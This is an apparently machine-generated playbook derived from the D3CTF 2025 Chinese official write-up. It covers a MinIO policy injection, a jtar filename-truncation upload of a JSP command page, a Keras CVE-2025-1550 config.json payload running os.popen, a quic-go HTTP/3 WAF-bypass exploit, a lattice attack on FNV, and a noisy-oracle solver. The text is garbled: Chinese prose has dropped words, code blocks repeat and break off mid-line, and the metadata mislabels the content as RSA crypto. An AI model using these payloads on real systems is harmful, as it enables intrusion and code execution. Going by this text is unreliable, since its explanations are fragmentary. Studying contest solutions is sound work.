# D3CTF-2025-Official-Writeup-CN

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-588F87E661B7A67A`
> Repository: D-3CTF/D3CTF-2025-Official-Writeup
> Original path: D3CTF-2025-Official-Writeup-CN.pdf
> Source: https://github.com/D-3CTF/D3CTF-2025-Official-Writeup/blob/17eb20e5eed7ba0c581cc4b55754ac75128c0460/D3CTF-2025-Official-Writeup-CN.pdf
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** D 3 CTF 2025 Official Writeup CN.pdf
**Difficulty:** 

## Description

https://github.com/kn1l/D3CTF2025-d3invitation 题目源码以及复现环境： web minio api web 题目提供了 服务和 的 接口，这个 服务可以通过上传的图片和输入 id 的 生成一个邀请函。 总结一下工作流程：

## Concept

https://github.com/kn1l/D3CTF2025-d3invitation 题目源码以及复现环境： web minio api web 题目提供了 服务和 的 接口，这个 服务可以通过上传的图片和输入 id 的 生成一个邀请函。 总结一下工作流程：

## Objective

Reproduce the documented solution for D3CTF-2025-Official-Writeup-CN and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- STS
- RCE
- ASCII
- ASCII (command 2)

## Tools

curl, netcat, python, pwntools, file, openssl, x64dbg, frida, pycryptodome, sage

## Phases

### analysis: STS

再对 解码后，我们会发现这是生成 临时凭证时使用的 ， 并且仔细观察可以发现这个 应该是依据上传图片的文件名 动态 生成的 题目没有进行任何过滤，我们可以尝试构造一个特殊的 对 进行 MinIO

**Expected:** sessionPolicy
policy
...
policy
object_name
...
object_name
policy

### exploitation: RCE

flag 件并放回 可解析目录，最终 获取 。 示例文件如下： payload. sp --> payload.jsp 文件名： 陪 jtar https://github.com/kamranzafar/jtar TarHeader 具体原理可查看 源码（ ）中 的 getNameBytes unicode 方法如下，使用 强制转换 文件名称时会导致字符截断， 打包后文件名称发生改变。 unicode 解题所使用的 字符可以参考以下脚本获取，只要可以转换为正常后缀的

**Expected:** Java

";
}
} catch (Exception e) {
output = "Error executing command: " + e.getMessage();
}
%>
...

Command Output

Executed Command: 

...
(byte)

### analysis: ASCII

멪 ⅳば 字符即可，例如 也是相同效果。 ） jtar github 23 pr 另外，其实选手如果有心注意的话，在 的 项目里有一条 年的 （最上 hint 方），是关于中文编码错误的修改（但并未被合并），可以作为一条潜在的 ，提醒 jtar 选手关注 的编码问题。

```python
Python
import unicodedata
```

**Expected:** payload.
...
for high in range(0x00, 0xFF + 1):
code_point = (high << 8) | low_byte
try:
char = chr(code_point)
name = unicodedata.name(char)
candidates.append((f"U+{code_point:04X}", char, name))
except ValueError:
continue
return candidates
...
ascii_character = "j" # "s","p"
byte_val = ord(ascii_character)
print(f"Possible original characters ({byte_val} → 0x{byte_val &
...
0xFF:02X}
:")
results = reverse_search(byte_val)
for cp, char, name in results:
print(f"{cp}: {char} - {name}")

### analysis: ASCII (command 2)

멪 ⅳば 字符即可，例如 也是相同效果。 ） jtar github 23 pr 另外，其实选手如果有心注意的话，在 的 项目里有一条 年的 （最上 hint 方），是关于中文编码错误的修改（但并未被合并），可以作为一条潜在的 ，提醒 jtar 选手关注 的编码问题。

```python
def reverse_search(byte_value):
low_byte = byte_value & 0xFF
candidates = []
```

**Expected:** payload.
...
for high in range(0x00, 0xFF + 1):
code_point = (high << 8) | low_byte
try:
char = chr(code_point)
name = unicodedata.name(char)
candidates.append((f"U+{code_point:04X}", char, name))
except ValueError:
continue
return candidates
...
ascii_character = "j" # "s","p"
byte_val = ord(ascii_character)
print(f"Possible original characters ({byte_val} → 0x{byte_val &
...
0xFF:02X}
:")
results = reverse_search(byte_val)
for cp, char, name in results:
print(f"{cp}: {char} - {name}")

### analysis: CVE-2025-1550.

此题目基于 keras.models.load_model keras 当调用函数 加载恶意 文件时，其中特殊构造的 config.json RCE (Remote Code Execution). 可以触发 修复推送可以在此处查询到： https://app.codecov.io/gh/keras-team/keras/pull/20751 这意味着可以任意加载模块。 只需要查找 的调用位置即可。 导入 ： 在 处调用 ： flag index.html 我们可以将 通过 回显。 keras 只需要替换普通 文件下的 ：

**Expected:** _retrieve_class_or_fn
...
os.popen
...
process_node
popen
...
config.json
...
JSON
json
{
"module": "keras.models",
"class_name": "Model",
"config": {
"name": "my_model",
"layers": [
{
"name": "layer_name",
"module": "os",
"class_name": "popen",
"config": "config",
"inbound_nodes": [
{
"args": [
"echo $FLAG > /app/index.html"
],
"kwargs": {}
}
]
}
...
],
"input_layers": "",
"output_layers": ""
}
}

### analysis: WAF

限制 Buffer ag 在上文我们利用脏 预填充了 两个字符，在处理第二个请求时，会在读取后 flag exp Content-Length go- 拼接出 字样，同时 选择了相同的 以保证两个请求从 buffer-pool buffer 的同一类池子里获取 quic-go Content-Length Exp 由于 会在发送时修正 字段的值，所以对于这段 需要一个 quic-go http3/request_writer.go 修改后的 ，即注释掉 中的下面几句代码

**Expected:** Go
package main
...
import (
"bytes"
"crypto/tls"
"fmt"
"github.com/quic-go/quic-go/http3"
"io"
"net/http"
"testing"
)
...
const
url
= "https://target:port"
...
func TestReq(t *testing.T) {
rt := &http3.RoundTripper{TLSClientConfig: &tls.Config{
InsecureSkipVerify: true,
}}
req, err := http.NewRequest("POST",
url
,
...
bytes.NewReader([]byte("I want 00ag ")))
if err != nil {
panic(err)
}
req.Header = http.Header{
"Host": []string{"localhost"},
"Content-Length": []string{"16"},
"User-Agent": []string{"curl/7.64.1"},
}
resp, err := rt.RoundTrip(req)
if err != nil {
fmt.Println(resp, err)
return
}
data, err := io.ReadAll(resp.Body)
if err != nil {
fmt.Println(string(data))
return
}
...
req, err = http.NewRequest("POST",
url
,
bytes.NewReader([]byte("I want fl")))
if err != nil {
panic(err)
}
req.Header = http.Header{
"Host": []string{"localhost"},
"Content-Length": []string{"16"},
"User-Agent": []string{"curl/7.64.1"},
}
resp, err = rt.RoundTrip(req)
fmt.Println(resp, err)
data, _ = io.ReadAll(resp.Body)
fmt.Println(string(data))
}
...
SQL
...
if shouldSendReqContentLength(req.Method, contentLength) {
f("content-length", strconv.FormatInt(contentLength, 10))
}

### analysis: d3fnv

Hellman NSU CRYPTO 2017 - Problem 4 - FNV2 本题最初的出题灵感来自 写的 Hash Shallow key break fnv 。 认为在 未知的情况下，依然有可能 掉 哈希函数。之后 我们一起找到了初步解决该问题的方法并设计了 这道题目。 Hellman FNV2 Hash 正如 解决 时所作的那样，我们需要将 视 为未知小系数多项式的单次求值操作： 𝑛 𝑛−1 𝑓 = 128𝑐 ⋅ k 𝑥 ⋅ 𝑘 ⋯ + 𝑥 mod 𝑝 0 0 𝑛−1 [−256, 256] 是 的第一个字符，而 则大多采样自 。 Nguyen-Stern algorithm 因为 和 实际都非常小，我们可以尝试使用 或者所谓 𝑇 , 𝑥 , ⋯ , 𝑥 的正交格方法来恢复矩阵 𝑋 = 𝑈 ⋅ (𝑐 ) 。这个矩阵实际上由原系数矩阵 𝑖,0 𝑖,0 𝑖,𝑛−1 𝑖

**Expected:** d3fnv
...
fnv_hash(value:str)
...
c0
value
xi
...
xi
c0

### analysis: , 𝑋

。 0 1 𝑖 𝑗 : 我们聚焦于如下线性方程 𝑛 𝑛−1 (128 ⋅ 𝑘 , 𝑘 , ⋯ , 𝑘, 1) ⋅ C = (𝑓 , 𝑓 , ⋯ , 𝑓 ). 0 1 𝑚−1 如果你尝试将上述方程中的系数矩阵 替换为 并做一次 ，你会得到 什么？ ′ brute- 我们的实验表明解向量 𝑘 和原始的 向量存在非平凡的交集。 因此通过 force key 来恢复出 的值是可行的。 fnv 以上现象初看可能有些奇怪。我们需要重新回顾下 哈希函数的结构来得到一种更 容易理解的解法。我们首先假设矩阵 的前两个行向量满足如下方程： 𝑥⃗ 𝑥⃗ = 𝑐⃗ , 𝑥⃗ − 𝑥⃗ = 𝑐⃗ 1 2 0 1 2 1 fnv 哈希函数的第一步操作如下： ⋅ 𝑘 mod 𝑝) ⊕ 𝑐 (128𝑐 𝑖,0 𝑖,1

**Expected:** C
X
solve_left()
...
key
...
X

### analysis: LLL

我们将上式中的异或运算等效视作加上或减去一个小整数。实际上 算法能够更加 fnv 精确帮助我们表达这一点。利用 的 𝑥⃗ , 𝑥⃗ ，我们可以将 哈希函数的第一步改写为： 0 1 (128𝑘 ⋅ (𝑥 𝑥 ) mod 𝑝) + (𝑥 − 𝑥 ) = 𝑥 ⋅ (128𝑘 + 1) + 𝑥 ⋅ (128𝑘 − 1) 𝑖,0 𝑖,1 𝑖,0 𝑖,1 𝑖,0 𝑖,1 fnv

**Expected:** X

### analysis: d3guess

这个题主要想考察的地方是对于有噪声影响时该如何进行二分，预期解是使用贝叶斯 算法进行二分。在得到容器的回应后并不会并不会将一半完全否定，也不会完全肯定 另一半，而是根据噪声给每个值一个相应的概率，最后再向容器传递概率最大的值。 challge1 challge2 challge1 题目分为两个部分， 和 。对于 我们只需要找到两个相邻值 challge2 得到的容器返回的值不同后就可以直接计算出随机数了，对于 使用贝叶斯算 2200 2112 法进行计算，但是由于需要在 组中成功 组，在时间和成功率上都是不够的， challge1 350 所以还需要进行随机数预测，在 中有 组，再通过贝叶斯计算出剩下的即 40min 10s 可进行随机数检测了。大约需要 的时间，本地需要 左右。 Exp:

```python
Python
from pwn import *
import math
from tqdm import trange
from gf2bv import LinearSystem
from gf2bv.crypto.mt import MT19937
```

**Expected:** N = 2**32
wins1 = 0
wins2 = 0
rounds1 = 350
times1 = 32
r = 0.1
rounds2 = 2200
times2 = 64
t = N // 6
u = {0.075: 2**32 - 1, 0.15: 5 * t + 3, 0.225: 4 * t + 2, 0.3: 3 *
t + 1, 0.375: 2 * t + 1, 0.45: t}
...
bs = 32
lin = LinearSystem([32] * 624)
mt = lin.gens()
rng = MT19937(mt)
zeros = []
...
forecast = False
forecast_list = []
...
p = remote("{target_ip}",31570)
# p = process(['python', 'd3guess/chal.py'])
[print(p.recvline()) for _ in '____']
...
L1 = 2**32 - 1
h1 = s(L1)
if h1 == 0.45:
L1 = t
...
L2 = 0
h2 = 0.075
h1 = 0.15
else:
L2 = L1 - t
if h1 == 0.15:
h2 = 0.225
else:
h2 = h1 + 0.075
...
for i in range(times1):
M = (L1 + L2) // 2
h = s(M)
if h == 'win':
zeros.append(rng.getrandbits(bs) ^ int(M - 1))
[rng.getrandbits(64) for _ in range(tt)]
forecast_list.append(tt)
win1 += 1
# print('GG', i)
return
if h == h1:
L1 = M
elif h == h2:
L2 = M
else:
print('error', h1, h2, h)
exit()
if abs(L1 - L2) == 1:
assert h1 != h2
if L1  h2 and s(L1 + u[h1]) == 'win':
zeros.append(rng.getrandbits(bs) ^ int(L1 + u[h1]
- 1))
[rng.getrandbits(64) for _ in range(tt)]
forecast_list.append(tt)
wins1 += 1
# print('GG', i)
return
elif s(L2 -

### analysis: d3guess (command 2)

这个题主要想考察的地方是对于有噪声影响时该如何进行二分，预期解是使用贝叶斯 算法进行二分。在得到容器的回应后并不会并不会将一半完全否定，也不会完全肯定 另一半，而是根据噪声给每个值一个相应的概率，最后再向容器传递概率最大的值。 challge1 challge2 challge1 题目分为两个部分， 和 。对于 我们只需要找到两个相邻值 challge2 得到的容器返回的值不同后就可以直接计算出随机数了，对于 使用贝叶斯算 2200 2112 法进行计算，但是由于需要在 组中成功 组，在时间和成功率上都是不够的， challge1 350 所以还需要进行随机数预测，在 中有 组，再通过贝叶斯计算出剩下的即 40min 10s 可进行随机数检测了。大约需要 的时间，本地需要 左右。 Exp:

```python
def guess1(times1):
global wins1
global forecast_list
tt = 0
def s(L):
nonlocal tt
L = str(L).encode()
p.sendlineafter(b'[d3ctf@oracle] give me a number > ', L)
ss = p.recvline()
if ss.strip() != b'you win':
tt += 1
h = float(ss.decode().split(': ')[-1])
return h
else: return 'win'
```

**Expected:** N = 2**32
wins1 = 0
wins2 = 0
rounds1 = 350
times1 = 32
r = 0.1
rounds2 = 2200
times2 = 64
t = N // 6
u = {0.075: 2**32 - 1, 0.15: 5 * t + 3, 0.225: 4 * t + 2, 0.3: 3 *
t + 1, 0.375: 2 * t + 1, 0.45: t}
...
bs = 32
lin = LinearSystem([32] * 624)
mt = lin.gens()
rng = MT19937(mt)
zeros = []
...
forecast = False
forecast_list = []
...
p = remote("{target_ip}",31570)
# p = process(['python', 'd3guess/chal.py'])
[print(p.recvline()) for _ in '____']
...
L1 = 2**32 - 1
h1 = s(L1)
if h1 == 0.45:
L1 = t
...
L2 = 0
h2 = 0.075
h1 = 0.15
else:
L2 = L1 - t
if h1 == 0.15:
h2 = 0.225
else:
h2 = h1 + 0.075
...
for i in range(times1):
M = (L1 + L2) // 2
h = s(M)
if h == 'win':
zeros.append(rng.getrandbits(bs) ^ int(M - 1))
[rng.getrandbits(64) for _ in range(tt)]
forecast_list.append(tt)
win1 += 1
# print('GG', i)
return
if h == h1:
L1 = M
elif h == h2:
L2 = M
else:
print('error', h1, h2, h)
exit()
if abs(L1 - L2) == 1:
assert h1 != h2
if L1  h2 and s(L1 + u[h1]) == 'win':
zeros.append(rng.getrandbits(bs) ^ int(L1 + u[h1]
- 1))
[rng.getrandbits(64) for _ in range(tt)]
forecast_list.append(tt)
wins1 += 1
# print('GG', i)
return
elif s(L2 -

### analysis: d3guess (command 3)

这个题主要想考察的地方是对于有噪声影响时该如何进行二分，预期解是使用贝叶斯 算法进行二分。在得到容器的回应后并不会并不会将一半完全否定，也不会完全肯定 另一半，而是根据噪声给每个值一个相应的概率，最后再向容器传递概率最大的值。 challge1 challge2 challge1 题目分为两个部分， 和 。对于 我们只需要找到两个相邻值 challge2 得到的容器返回的值不同后就可以直接计算出随机数了，对于 使用贝叶斯算 2200 2112 法进行计算，但是由于需要在 组中成功 组，在时间和成功率上都是不够的， challge1 350 所以还需要进行随机数预测，在 中有 组，再通过贝叶斯计算出剩下的即 40min 10s 可进行随机数检测了。大约需要 的时间，本地需要 左右。 Exp:

```python
def guess2(times2, forecast):
global wins2
global forecast_list
low = 1
high = (1 << 32) - 1
segments = [(low, high, 1.0)]
for attempt in range(times2):
total_weight = sum(seg[2] for seg in segments)
if total_weight == 0:
break
```

**Expected:** N = 2**32
wins1 = 0
wins2 = 0
rounds1 = 350
times1 = 32
r = 0.1
rounds2 = 2200
times2 = 64
t = N // 6
u = {0.075: 2**32 - 1, 0.15: 5 * t + 3, 0.225: 4 * t + 2, 0.3: 3 *
t + 1, 0.375: 2 * t + 1, 0.45: t}
...
bs = 32
lin = LinearSystem([32] * 624)
mt = lin.gens()
rng = MT19937(mt)
zeros = []
...
forecast = False
forecast_list = []
...
p = remote("{target_ip}",31570)
# p = process(['python', 'd3guess/chal.py'])
[print(p.recvline()) for _ in '____']
...
L1 = 2**32 - 1
h1 = s(L1)
if h1 == 0.45:
L1 = t
...
L2 = 0
h2 = 0.075
h1 = 0.15
else:
L2 = L1 - t
if h1 == 0.15:
h2 = 0.225
else:
h2 = h1 + 0.075
...
for i in range(times1):
M = (L1 + L2) // 2
h = s(M)
if h == 'win':
zeros.append(rng.getrandbits(bs) ^ int(M - 1))
[rng.getrandbits(64) for _ in range(tt)]
forecast_list.append(tt)
win1 += 1
# print('GG', i)
return
if h == h1:
L1 = M
elif h == h2:
L2 = M
else:
print('error', h1, h2, h)
exit()
if abs(L1 - L2) == 1:
assert h1 != h2
if L1  h2 and s(L1 + u[h1]) == 'win':
zeros.append(rng.getrandbits(bs) ^ int(L1 + u[h1]
- 1))
[rng.getrandbits(64) for _ in range(tt)]
forecast_list.append(tt)
wins1 += 1
# print('GG', i)
return
elif s(L2 -

## Source

- Repository: `D-3CTF/D3CTF-2025-Official-Writeup`
- Path: `D3CTF-2025-Official-Writeup-CN.pdf`
- Commit: `17eb20e5eed7ba0c581cc4b55754ac75128c0460`
- URL: https://github.com/D-3CTF/D3CTF-2025-Official-Writeup/blob/17eb20e5eed7ba0c581cc4b55754ac75128c0460/D3CTF-2025-Official-Writeup-CN.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
